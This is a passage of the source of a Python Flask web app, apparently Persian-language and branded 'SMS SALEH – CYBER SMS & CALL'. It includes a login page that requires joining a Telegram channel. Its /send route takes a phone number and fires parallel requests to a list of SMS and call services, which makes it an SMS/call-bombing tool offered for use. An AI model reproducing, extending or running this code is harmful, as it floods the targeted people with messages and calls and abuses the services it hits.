  * { box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Tahoma, sans-serif; }
  html, body { margin: 0; padding: 0; background: #000; color: #e0ffe0;
               min-height: 100vh; display: flex; align-items: center; justify-content: center; }
  .box { width: 100%; max-width: 400px; padding: 30px 20px; text-align: center; }
  .logo { width: 100px; height: 100px; border-radius: 50%; border: 2px solid #d4af37;
          box-shadow: 0 0 30px rgba(212,175,55,.6); margin-bottom: 16px; object-fit: cover; }
  h1 { color: #00ff41; text-shadow: 0 0 15px #00ff41, 0 0 30px #00cc33;
       font-size: 26px; letter-spacing: 2px; margin: 0 0 6px; }
  .subtitle { color: #008f11; font-size: 11px; letter-spacing: 3px;
              margin: 0 0 28px; font-family: monospace; }
  .msg { background: rgba(0,255,65,0.08); border: 1px solid rgba(0,255,65,0.3);
         border-radius: 12px; padding: 14px; margin-bottom: 20px; font-size: 13px;
         color: #00ff41; line-height: 1.9; text-align: right; }
  .tg-button {
    display: inline-flex; align-items: center; justify-content: center;
    width: 100%; padding: 14px; background: #0088cc; color: #fff;
    border: none; border-radius: 10px; font-size: 15px; font-weight: 700;
    cursor: pointer; text-decoration: none; margin-bottom: 16px;
    transition: transform 0.1s, background 0.2s;
  }
  .tg-button:active { transform: scale(0.98); }
  .tg-button:hover { background: #0077b3; }
  .hint { color: #4d7a4d; font-size: 12px; margin-top: 20px; line-height: 1.8; }
  .status { margin-top: 16px; padding: 10px; border-radius: 8px; font-size: 13px; }
  .status.waiting { background: rgba(0,255,65,0.1); color: #00ff41; }
  .status.error { background: rgba(255,42,42,0.1); color: #ff2a2a; }
</style>
</head>
<body>
<div class="box">
  <img src="/logo.png" alt="SMS SALEH" class="logo" onerror="this.style.display='none'">
  <h1>SMS SALEH</h1>
  <p class="subtitle">CYBER SMS &amp; CALL</p>

  <div class="msg">
    🔒 <b>دسترسی محدود</b><br>
    برای استفاده از برنامه، لطفاً ابتدا در کانال تلگرام ما عضو شوید.
  </div>

  <button class="tg-button" onclick="startLogin()">
    🔐 ورود با تلگرام
  </button>

  <div class="hint">
    با زدن دکمه، به ربات تلگرام می‌روید.<br>
    دستور عضویت را دریافت می‌کنید، عضو کانال شوید و دکمه «عضو شدم» را بزنید.
  </div>

  <div class="status" id="status" style="display:none"></div>
</div>

<script>
let pollInterval = null;

async function startLogin() {
  try {
    const res = await fetch("/start-login", { method: "POST" });
    const data = await res.json();
    if (data.error) {
      showStatus(data.error, "error");
      return;
    }

    localStorage.setItem("verify_token", data.token);
    sessionStorage.setItem("verify_token", data.token);

    showStatus("در حال انتقال به تلگرام...", "waiting");
    window.location.href = "https://t.me/" + data.bot_username + "?start=" + data.token;

    setTimeout(() => startPolling(data.token), 2000);
  } catch (e) {
    showStatus("خطا در ارتباط با سرور", "error");
  }
}

function startPolling(token) {
  if (pollInterval) clearInterval(pollInterval);
  pollInterval = setInterval(async () => {
    try {
      const res = await fetch("/check-status/" + token);
      const data = await res.json();
      if (data.verified) {
        clearInterval(pollInterval);
        showStatus("✅ تأیید شد! در حال ورود...", "waiting");
        setTimeout(() => window.location.href = "/", 1000);
      } else {
        showStatus("⏳ منتظر تأیید عضویت...", "waiting");
      }
    } catch (e) {}
  }, 3000);
}

function showStatus(text, type) {
  const el = document.getElementById("status");
  el.style.display = "block";
  el.className = "status " + type;
  el.textContent = text;
}

const existingToken = localStorage.getItem("verify_token");
if (existingToken) {
  startPolling(existingToken);
}
</script>
</body>
</html>
"""


# ================== روت‌ها ==================
@app.route("/login")
def login():
    return HTML_LOGIN


@app.route("/start-login", methods=["POST"])
def start_login():
    token = secrets.token_urlsafe(16)
    VERIFY_TOKENS[token] = {
        "chat_id": None,
        "verified": False,
        "created": time.time()
    }
    return jsonify({
        "token": token,
        "bot_username": BOT_USERNAME,
        "deep_link": f"https://t.me/{BOT_USERNAME}?start={token}"
    })


@app.route("/check-status/<token>")
def check_status(token):
    info = VERIFY_TOKENS.get(token)
    if not info:
        return jsonify({"verified": False})

    if time.time() - info["created"] > TOKEN_TTL:
        VERIFY_TOKENS.pop(token, None)
        return jsonify({"verified": False})

    if info["verified"] and info["chat_id"]:
        session["chat_id"] = info["chat_id"]
        VERIFY_TOKENS.pop(token, None)
        return jsonify({"verified": True})

    return jsonify({"verified": False})


@app.route("/")
def index():
    if "chat_id" not in session:
        return redirect(url_for("login"))
    return HTML_APP


@app.route("/logout")
def logout():
    session.clear()
    return redirect(url_for("login"))


@app.route("/manifest.json")
def manifest():
    return send_from_directory(BASE_DIR, "manifest.json",
                               mimetype="application/manifest+json")


@app.route("/sw.js")
def sw():
    return send_from_directory(BASE_DIR, "sw.js",
                               mimetype="application/javascript")


@app.route("/logo.png")
def logo():
    return send_from_directory(BASE_DIR, "logo.png")


@app.route("/send", methods=["POST"])
def send():
    if "chat_id" not in session:
        return jsonify({"error": "ابتدا وارد شوید"}), 401

    chat_id = session["chat_id"]
    if not check_channel_member(chat_id):
        session.clear()
        return jsonify({"error": "شما از کانال خارج شده‌اید! لطفاً دوباره عضو شوید"}), 403

    if not SEND_ENABLED:
        return jsonify({"error": "ارسال غیرفعال شده است"}), 403

    data = request.get_json(silent=True) or {}
    phone = data.get("phone", "")
    mode = data.get("mode", "both")

    ctx = normalize_phone(phone)
    if not ctx:
        return jsonify({"error": "شماره نامعتبر است"}), 400

    if mode == "sms":
        targets = [s for s in SERVICES if "sms" in s.get("tags", [])]
    elif mode == "call":
        targets = [s for s in SERVICES if "call" in s.get("tags", [])]
    else:
        targets = SERVICES

    if not targets:
        return jsonify({"error": "سرویسی برای این حالت پیدا نشد"}), 400

    results = []
    threads = []

    def worker(svc):
        results.append(send_one(svc, ctx))

    for svc in targets:
        t = Thread(target=worker, args=(svc,), daemon=True)
        t.start()
        threads.append(t)

    for t in threads:
        t.join(timeout=12)

    results.sort(key=lambda x: (not x["ok"], x["name"]))
    return jsonify({"results": results, "mode": mode})


# ================== راه‌اندازی Webhook ==================
@app.route("/setup-webhook")
def setup_webhook():
    host = request.host
    webhook_url = f"https://{host}/telegram-webhook"
    try:
        r = requests.get(
            f"https://api.telegram.org/bot{BOT_TOKEN}/setWebhook",
            params={"url": webhook_url},
            timeout=10
        )
        data = r.json()
        return jsonify({
            "webhook_url": webhook_url,
            "telegram_response": data
        })
    except Exception as e:
        return jsonify({"error": str(e)}), 500


@app.route("/webhook-info")
def webhook_info():
    try:
        r = requests.get(
            f"https://api.telegram.org/bot{BOT_TOKEN}/getWebhookInfo",
            timeout=10
        )
        return jsonify(r.json())
    except Exception as e:
        return jsonify({"error": str(e)}), 500


if __name__ == "__main__":
    print("⚠️  روی http://127.0.0.1:5000 اجرا می‌شود")
    app.run(host="0.0.0.0", port=5000, debug=False)
